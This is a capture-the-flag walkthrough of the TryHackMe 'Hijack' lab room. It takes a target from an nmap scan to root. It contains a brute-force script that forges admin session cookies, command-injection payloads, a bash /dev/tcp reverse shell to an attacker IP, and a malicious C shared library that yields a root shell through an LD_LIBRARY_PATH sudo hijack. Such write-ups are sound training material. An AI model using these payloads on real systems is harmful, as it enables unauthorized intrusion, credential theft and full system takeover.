# TryHackMe: Hijack

Room: https://tryhackme.com/room/hijack

Comprehensive walkthrough covering reconnaissance, authentication bypass, command execution, lateral movement, and privilege escalation.

## Attack Flow

1. [Reconnaissance](#1-reconnaissance)
2. [Web App & Cookie Inspection](#2-web-application-analysis--cookie-inspection)
3. [NFS Looting](#3-mounting-nfs-storage--finding-credentials)
4. [FTP Loot & Cookie Forgery](#4-ftp-user-access)
5. [Admin Panel Takeover](#5-cookie-manipulation-and-admin-access)
6. [Command Injection](#6-command-injection-on-admin-page)
7. [Reverse Shell](#7-reverse-shell-to-kali-machine)
8. [Local Enumeration](#8-enumeration-and-rick-credentials-discovery)
9. [SSH as Rick](#9-ssh-to-rick-user-and-capture-the-user-flag)
10. [Privilege Escalation](#10-privilege-escalation-to-root)
11. [Root Flag](#11-captured-the-root-flag)

---

## 1. Reconnaissance

Scan the target for open ports and services:

```bash
nmap -p- -sV -O $TARGET
```

Findings: FTP, SSH, HTTP (Apache/PHP), and NFS; OS fingerprint Linux 4.4.

## 2. Web Application Analysis & Cookie Inspection

Sign up as a new user, capture the `PHPSESSID` cookie, and decode it:

```bash
echo "dXNlcjplMTBhZGMzOTQ5YmE1OWFiYmU1NmUwNTdmMjBmODgzZQ==" | base64 -d
```

Observation: session cookie is simply `username:md5(password)`; no server-side validation.

## 3. Mounting NFS Storage & Finding Credentials

```bash
showmount -e $TARGET
sudo mkdir -p /mnt/nfs
sudo mount -t nfs $TARGET:/exported_path /mnt/nfs
ls -la /mnt/nfs
```

Encountered UID mismatch; create a matching user to read the share:

```bash
sudo useradd hijack -u 1003 -m -s /bin/bash
sudo su - hijack
```

Result: discovered an admin note listing FTP credentials.

## 4. FTP User Access

Use the recovered credentials to grab artifacts such as `.from_admin.txt` and `.passwords_list.txt`.

## 5. Cookie Manipulation and Admin Access

Automate MD5 + Base64 generation for each candidate password and test the admin panel:

```python
import hashlib, base64, requests

url = "http://$TARGET/administration.php"
username = "admin"
password_file = ".passwords_list.txt"

with open(password_file, "r") as handle:
    passwords = [line.strip() for line in handle]

for password in passwords:
    md5_hash = hashlib.md5(password.encode()).hexdigest()
    session_str = f"{username}:{md5_hash}"
    session_b64 = base64.b64encode(session_str.encode()).decode()
    cookies = {"PHPSESSID": session_b64}
    response = requests.get(url, cookies=cookies)
    if "access denied" not in response.text.lower():
        print(f"Success with password: {password}")
        break
```

Outcome: authenticated to `/administration.php` as admin.

## 6. Command Injection on Admin Page

The service status form executes user-supplied commands. Quick proof-of-concept:

```
ssh; id
ssh; whoami
```

Verified code execution as `www-data`.

## 7. Reverse Shell to Kali Machine

Listener on attacker box:

```bash
nc -lvnp 4444
```

Payload delivered through the vulnerable form:

```
bash -c 'bash -i >& /dev/tcp/KALI_IP/4444 0>&1'
```

Result: interactive shell as `www-data`.

## 8. Enumeration and Rick Credentials Discovery

```bash
ls /var/www/html
cat /var/www/html/config.php
```

`config.php` exposed Rick's SSH credentials.

## 9. SSH to Rick User and Capture the User Flag

```bash
ssh rick@$TARGET
cat /home/rick/user.txt
```

User flag collected.

## 10. Privilege Escalation to Root

### a. Sudo Permissions

```bash
sudo -l
```

Rick can run `/usr/sbin/apache2` as root while preserving `LD_LIBRARY_PATH`.

### b. LD_LIBRARY_PATH Hijack

```c
// libcrypt.c
#include <stdio.h>
#include <stdlib.h>

void __attribute__ ((constructor)) init() {
    setuid(0);
    setgid(0);
    system("/bin/bash -p");
}
```

Compile and stage:

```bash
gcc -fPIC -shared -o libcrypt.so.1 libcrypt.c
mkdir /tmp/evil
cp libcrypt.so.1 /tmp/evil/
```

Trigger sudo with the poisoned library:

```bash
sudo LD_LIBRARY_PATH=/tmp/evil /usr/sbin/apache2 -f /etc/apache2/apache2.conf -d /etc/apache2
```

Immediate root shell.

## 11. Captured the Root Flag

```bash
cat /root/root.txt
```

Mission complete. Chain involved network recon, NFS credential harvesting, cookie forgery, command injection, reverse shell, credential reuse, and LD_LIBRARY_PATH hijacking for privilege escalation.

## Summary

| Step | Technique | Result |
| --- | --- | --- |
| 1 | Nmap full port + service scan | FTP, SSH, HTTP, NFS enumerated |
| 2 | Decode `PHPSESSID` cookie | Cookie = `username:md5(password)` |
| 3 | Mount NFS, UID-match local user | Recovered FTP credentials |
| 4 | FTP login | Looted `.from_admin.txt`, `.passwords_list.txt` |
| 5 | Forge admin cookie (MD5 + Base64) | Authenticated to admin panel |
| 6 | Command injection in status form | RCE as `www-data` |
| 7 | Reverse shell via injected payload | Interactive `www-data` shell |
| 8 | Read `config.php` | Rick's SSH credentials |
| 9 | SSH as rick | User flag |
| 10 | `LD_LIBRARY_PATH` hijack on `sudo apache2` | Root shell |
| 11 | Read `/root/root.txt` | Root flag |
